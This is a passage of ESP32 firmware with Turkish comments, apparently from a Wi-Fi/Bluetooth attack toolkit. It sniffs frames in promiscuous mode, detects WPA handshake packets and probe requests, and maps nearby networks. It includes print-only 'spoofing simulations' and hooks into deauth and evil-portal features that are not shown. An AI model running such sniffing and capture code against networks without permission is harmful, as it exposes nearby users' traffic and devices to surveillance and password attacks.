            probePacketAnalysis(pkt, type);
            break;
        default:
            break; // Bir şey yapma
    }
}

// ---- Alt Analiz Fonksiyonları (IRAM_ATTR kaldırıldı) ----

// Orijinal advancedPacketHandler'dan dönüştürüldü
void advancedPacketAnalysis(wifi_promiscuous_pkt_t *pkt, wifi_promiscuous_pkt_type_t type) {
    wifi_pkt_rx_ctrl_t ctrl = pkt->rx_ctrl;
    uint8_t *frame = pkt->payload;
    uint16_t frameType = (frame[0] & 0xFC) >> 2;
    
    // Sadece ilginç paketleri logla
    switch(frameType) {
        case 0xB0: // Authentication
            Serial.printf(PSTR("AUTH on CH:%d RSSI:%d\n"), ctrl.channel, ctrl.rssi);
            break;
        case 0xC0: // Deauthentication
            Serial.printf(PSTR("DEAUTH on CH:%d RSSI:%d\n"), ctrl.channel, ctrl.rssi);
            break;
        case 0x40: // Probe Request
            if (packetCount % 50 == 0) { // Çok spamlamasın
                Serial.printf(PSTR("PROBE_REQ CH:%d\n"), ctrl.channel);
            }
            break;
    }
}

// Orijinal handshakePacketHandler'dan dönüştürüldü
void handshakePacketAnalysis(wifi_promiscuous_pkt_t *pkt, wifi_promiscuous_pkt_type_t type) {
    static int handshakeCount = 0; // Bu sayaç burada lokal kalmalı
    uint8_t *frame = pkt->payload;
    uint16_t frameType = (frame[0] & 0xFC) >> 2;
    
    // EAPOL frame tespiti (basitleştirilmiş)
    if (frameType == 0x20 && pkt->rx_ctrl.sig_len > 50) { // Data frame
        // EAPOL paketlerini kontrol et (WPA handshake)
        if (frame[32] == 0x88 && frame[33] == 0x8e) { // EAPOL ethertype
            handshakeCount++;
            Serial.printf(PSTR("Handshake packet detected! Count: %d\n"), handshakeCount);
        }
    }
}

// Orijinal probePacketHandler'dan dönüştürüldü
void probePacketAnalysis(wifi_promiscuous_pkt_t *pkt, wifi_promiscuous_pkt_type_t type) {
    uint8_t *frame = pkt->payload;
    uint16_t frameType = (frame[0] & 0xFC) >> 2;
    
    if (frameType == 0x40) { // Probe request
        Serial.printf(PSTR("PROBE: Device searching... CH:%d RSSI:%d\n"), 
                      pkt->rx_ctrl.channel, pkt->rx_ctrl.rssi);
    }
}

// ---- Paket Modlarını Başlatan Fonksiyonlar ----

void startPacketCapture() {
    packetCapture = true;
    packetCount = 0;
    currentPacketMode = MODE_BASIC; // Temel modu ayarla
    Serial.println(F("\nBasic packet capture started!"));
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&globalPacketHandler);
}

void startMonitorMode() {
    packetCapture = true;
    packetCount = 0;
    currentPacketMode = MODE_MONITOR; // Monitör modunu ayarla
    Serial.println(F("\nStarting Monitor Mode..."));
    Serial.println(F("Analyzing all traffic... Press 'x' to stop"));
    WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&globalPacketHandler);
    // 'while' döngüsü kaldırıldı, 'x' komutu ana menüden işlenecek
}

void captureHandshakes() {
    packetCapture = true;
    packetCount = 0;
    currentPacketMode = MODE_HANDSHAKE; // Handshake modunu ayarla
    Serial.println(F("\n=== WPA HANDSHAKE CAPTURE ==="));
    Serial.println(F("Monitoring for WPA handshakes... Press 'x' to stop"));
    WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&globalPacketHandler);
    // 'while' döngüsü kaldırıldı
}

void probeAnalysis() {
    packetCapture = true;
    packetCount = 0;
    currentPacketMode = MODE_PROBE; // Probe modunu ayarla
    Serial.println(F("\n=== PROBE REQUEST ANALYSIS ==="));
    Serial.println(F("Monitoring probe requests... Press 'x' to stop"));
    WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&globalPacketHandler);
    // 'while' döngüsü kaldırıldı
}


void stopPacketCapture() {
    if (packetCapture) {
        packetCapture = false;
        currentPacketMode = MODE_NONE;
        esp_wifi_set_promiscuous(false);
        Serial.printf(PSTR("\nCapture stopped! Total packets: %d\n"), packetCount);
    }
}

void showPacketStats() {
    Serial.println(F("\nPacket Statistics:"));
    Serial.printf(PSTR("Total packets: %d\n"), packetCount);
    Serial.printf(PSTR("Capture active: %s\n"), packetCapture ? "YES" : "NO");
    Serial.print(F("Current Mode: "));
    switch(currentPacketMode) {
        case MODE_BASIC: Serial.println(F("Basic Count")); break;
        case MODE_MONITOR: Serial.println(F("Monitor Mode")); break;
        case MODE_HANDSHAKE: Serial.println(F("Handshake Capture")); break;
        case MODE_PROBE: Serial.println(F("Probe Analysis")); break;
        default: Serial.println(F("NONE")); break;
    }
}

void resetPacketData() {
    packetCount = 0;
    Serial.println(F("Packet data cleared!"));
}

void showPacketFilters() {
    Serial.println(F("\n=== PACKET FILTERS (Current) ==="));
    Serial.println(F("Moda bağlı olarak yakalanan paket tipleri:"));
    Serial.println(F(" - Monitor: AUTH, DEAUTH, PROBE"));
    Serial.println(F(" - Handshake: EAPOL (WPA)"));
    Serial.println(F(" - Probe: PROBE_REQ"));
    Serial.println(F("================================="));
}


// =================================
//      GELİŞMİŞ FONKSİYONLAR
// =================================

// Sadece bir tane handleAdvancedCommands()
void handleAdvancedCommands(char cmd) {
    switch(cmd) {
        case '1': showSystemInfo(); break;
        case '2': 
        { // HATA 3: 'case' bloğu için scope (parantez) eklendi
            Serial.println(F("Factory reset? Type 'YES' to confirm (10s timeout)"));
            String confirm = "";
            unsigned long timeout = millis() + 10000; // 10 saniye timeout
            while (confirm != "YES" && millis() < timeout) {
                if (Serial.available()) {
                    confirm = Serial.readString();
                    confirm.trim();
                }
            }
            if (confirm == "YES") {
                factoryReset();
            } else {
                Serial.println(F("Factory reset cancelled"));
            }
            break;
        } // HATA 3: Scope (parantez) kapatıldı
        case 'a': networkDiscovery(); break;
        case 'b': securityTest(); break;
        case 'c': signalStrengthAnalysis(); break;
        case 'm': networkMapping(); break; // 'm'
        case 'f': gpsSpoof(); break;
        case 'g': bluetoothSpoof(); break;
    }
}


void networkDiscovery() {
    Serial.println(F("\n=== NETWORK DISCOVERY ==="));
    Serial.println(F("Scanning for WiFi and Bluetooth..."));
    Serial.println(F("========================="));
    
    // WiFi tarama
    advancedWifiScan();
    
    delay(2000);
    
    // Bluetooth tarama
    advancedBTScan();
    
    Serial.println(F("Network discovery completed!"));
}

void securityTest() {
    Serial.println(F("\n=== SECURITY TEST ==="));
    Serial.println(F("Testing network security..."));
    
    WiFi.mode(WIFI_STA);
    int n = WiFi.scanNetworks();
    int openNetworks = 0;
    int wepNetworks = 0;
    int wpaNetworks = 0;
    int wpa2Networks = 0;
    
    for (int i = 0; i < n; ++i) {
        wifi_auth_mode_t encType = WiFi.encryptionType(i);
        switch(encType) {
            case WIFI_AUTH_OPEN: openNetworks++; break;
            case WIFI_AUTH_WEP: wepNetworks++; break;
            case WIFI_AUTH_WPA_PSK: wpaNetworks++; break;
            case WIFI_AUTH_WPA2_PSK: wpa2Networks++; break;
            default: break;
        }
    }
    
    Serial.println(F("\n=== SECURITY REPORT ==="));
    Serial.printf(PSTR("Total networks: %d\n"), n);
    Serial.printf(PSTR("Open networks: %d (CRITICAL)\n"), openNetworks);
    Serial.printf(PSTR("WEP networks: %d (HIGH RISK)\n"), wepNetworks);
    Serial.printf(PSTR("WPA networks: %d (MEDIUM RISK)\n"), wpaNetworks);
    Serial.printf(PSTR("WPA2 networks: %d (LOW RISK)\n"), wpa2Networks);
    
    Serial.println(F("\n=== RECOMMENDATIONS ==="));
    if (openNetworks > 0) {
        Serial.println(F("- Avoid open networks"));
        Serial.println(F("- Use VPN if necessary"));
    }
    if (wepNetworks > 0) {
        Serial.println(F("- WEP is easily crackable"));
        Serial.println(F("- Upgrade to WPA2/WPA3"));
    }
    Serial.println(F("======================="));
}

void signalStrengthAnalysis() {
    Serial.println(F("\n=== SIGNAL STRENGTH ANALYSIS ==="));
    
    WiFi.mode(WIFI_STA);
    int n = WiFi.scanNetworks();
    
    int veryStrong = 0, strong = 0, medium = 0, weak = 0;
    
    for (int i = 0; i < n; ++i) {
        int rssi = WiFi.RSSI(i);
        if (rssi > -50) veryStrong++;
        else if (rssi > -60) strong++;
        else if (rssi > -70) medium++;
        else weak++;
    }
    
    Serial.printf(PSTR("Very Strong (>-50dBm): %d\n"), veryStrong);
    Serial.printf(PSTR("Strong (-50 to -60dBm): %d\n"), strong);
    Serial.printf(PSTR("Medium (-60 to -70dBm): %d\n"), medium);
    Serial.printf(PSTR("Weak (<-70dBm): %d\n"), weak);
    
    Serial.println(F("\n=== INTERFERENCE ANALYSIS ==="));
    
    int channelUsage[14] = {0}; // Channels 1-13
    
    for (int i = 0; i < n; ++i) {
        int channel = WiFi.channel(i);
        if (channel >= 1 && channel <= 13) {
            channelUsage[channel]++;
        }
    }
    
    Serial.println(F("Channel usage:"));
    for (int i = 1; i <= 13; i++) {
        if (channelUsage[i] > 0) {
            Serial.printf(PSTR("Channel %d: %d networks"), i, channelUsage[i]);
            if (channelUsage[i] > 3) {
                Serial.print(F(" (CONGESTED)"));
            }
            Serial.println();
        }
    }
    
    int minUsage = 999;
    int bestChannels[5];
    int bestCount = 0;
    
    for (int i = 1; i <= 13; i++) {
        if (channelUsage[i] < minUsage) {
            minUsage = channelUsage[i];
        }
    }
    
    for (int i = 1; i <= 13 && bestCount < 5; i++) {
        if (channelUsage[i] == minUsage) {
            bestChannels[bestCount++] = i;
        }
    }
    
    Serial.print(F("\nRecommended channels: "));
    for (int i = 0; i < bestCount; i++) {
        Serial.printf(PSTR("%d"), bestChannels[i]);
        if (i < bestCount - 1) Serial.print(F(", "));
    }
    Serial.println();
    Serial.println(F("================================"));
}


void gpsSpoof() {
    Serial.println(F("\n=== GPS SPOOFING (SIMULATION) ==="));
    Serial.println(F("Simulating fake GPS coordinates..."));
    
    float fakeLat = 40.7128; // New York coordinates
    float fakeLon = -74.0060;
    
    Serial.println(F("Broadcasting fake GPS data:"));
    Serial.printf(PSTR("Latitude: %.4f\n"), fakeLat);
    Serial.printf(PSTR("Longitude: %.4f\n"), fakeLon);
    Serial.println(F("Location: New York City"));
    
    for (int i = 0; i < 5; i++) {
        Serial.printf(PSTR("GPS Beacon (Sim) %d sent\n"), i+1);
        delay(500);
        fakeLat += (random(-10, 10) / 10000.0);
        fakeLon += (random(-10, 10) / 10000.0);
    }
    Serial.println(F("GPS spoofing simulation completed"));
}

void bluetoothSpoof() {
    Serial.println(F("\n=== BLUETOOTH SPOOFING (SIMULATION) ==="));
    Serial.println(F("Simulating fake Bluetooth devices..."));
    
    const char* fakeNames[] = {
        "iPhone 13 Pro", "Samsung Galaxy S21", "AirPods Pro", "MacBook Pro", "Tesla Model S"
    };
    
    for (int i = 0; i < 5; i++) {
        Serial.printf(PSTR("Creating fake device: %s\n"), fakeNames[i]);
        Serial.printf(PSTR("MAC: %02X:%02X:%02X:%02X:%02X:%02X\n"), 
                      random(0x00, 0xFF), random(0x00, 0xFF), random(0x00, 0xFF),
                      random(0x00, 0xFF), random(0x00, 0xFF), random(0x00, 0xFF));
        delay(500);
    }
    Serial.println(F("Bluetooth spoofing simulation completed"));
}

void networkMapping() {
    Serial.println(F("\n=== NETWORK MAPPING ==="));
    Serial.println(F("Creating network topology map..."));
    
    WiFi.mode(WIFI_STA);
    int n = WiFi.scanNetworks();
    
    Serial.println(F("\nNetwork Map:"));
    Serial.println(F("============"));
    
    for (int i = 0; i < n; ++i) {
        Serial.printf(PSTR("\n[AP %d] %s\n"), i+1, WiFi.SSID(i).c_str());
        Serial.printf(PSTR("├─ MAC: %s\n"), WiFi.BSSIDstr(i).c_str());
        Serial.printf(PSTR("├─ Channel: %d\n"), WiFi.channel(i));
        Serial.printf(PSTR("├─ RSSI: %d dBm\n"), WiFi.RSSI(i));
        
        wifi_auth_mode_t encType = WiFi.encryptionType(i);
        Serial.print(F("└─ Security: "));
        switch(encType) {
            case WIFI_AUTH_OPEN: Serial.println(F("OPEN")); break;
            case WIFI_AUTH_WEP: Serial.println(F("WEP")); break;
            case WIFI_AUTH_WPA_PSK: Serial.println(F("WPA")); break;
            case WIFI_AUTH_WPA2_PSK: Serial.println(F("WPA2")); break;
            case WIFI_AUTH_WPA_WPA2_PSK: Serial.println(F("WPA/WPA2")); break;
            default: Serial.println(F("UNKNOWN")); break;
        }
    }
    Serial.println(F("\nNetwork mapping completed"));
}

// =================================
//        SİSTEM FONKSİYONLARI
// =================================

void stopAllActivities() {
    if (deauthActive) {
        stopDeauth();
    }
    if (btScanActive) {
        stopBTScan();
    }
    if (portalActive) {
        stopEvilPortal();
    }
    if (packetCapture) {
        stopPacketCapture();
    }
    Serial.println(F("All activities stopped!"));
    statusLED(1); // Hazır moduna dön
}

void showSystemInfo() {
    Serial.println(F("\n=== SYSTEM INFO ==="));
    Serial.printf(PSTR("Free Heap: %d bytes\n"), ESP.getFreeHeap());
    Serial.printf(PSTR("Min Free Heap: %d bytes\n"), ESP.getMinFreeHeap());
    Serial.printf(PSTR("Heap Size: %d bytes\n"), ESP.getHeapSize());
    Serial.printf(PSTR("Chip Revision: %d\n"), ESP.getChipRevision());
    Serial.printf(PSTR("CPU Freq: %d MHz\n"), ESP.getCpuFreqMHz());
    Serial.printf(PSTR("Flash Size: %d bytes\n"), ESP.getFlashChipSize());
    Serial.printf(PSTR("Flash Speed: %d Hz\n"), ESP.getFlashChipSpeed());
    Serial.println(F("==================="));
}

void factoryReset() {
    Serial.println(F("\nFactory Reset initiated..."));
    stopAllActivities();
    
    // Clear all data
    capturedData = "";
    victimCount = 0;
    packetCount = 0;
    btDeviceCount = 0;
    deauthPacketCount = 0;
    
    // Reset WiFi
    WiFi.disconnect(true);
    WiFi.mode(WIFI_OFF);
    delay(1000);
    WiFi.mode(WIFI_STA);
    
    // Reset BLE
    if (pBLEScan) {
        pBLEScan->stop();
        pBLEScan->clearResults();
        BLEDevice::deinit(false);
        pBLEScan = nullptr;
    }
    
    Serial.println(F("Factory reset completed!"));
    Serial.println(F("System restarting..."));
    delay(1000);
    ESP.restart();
}

void handleError(const char* error) {
    Serial.print(F("ERROR: "));
    Serial.println(error);
}

void handleWarning(const char* warning) {
    Serial.print(F("WARNING: "));
    Serial.println(warning);
}

// =================================
//           KOD SONU
// =================================

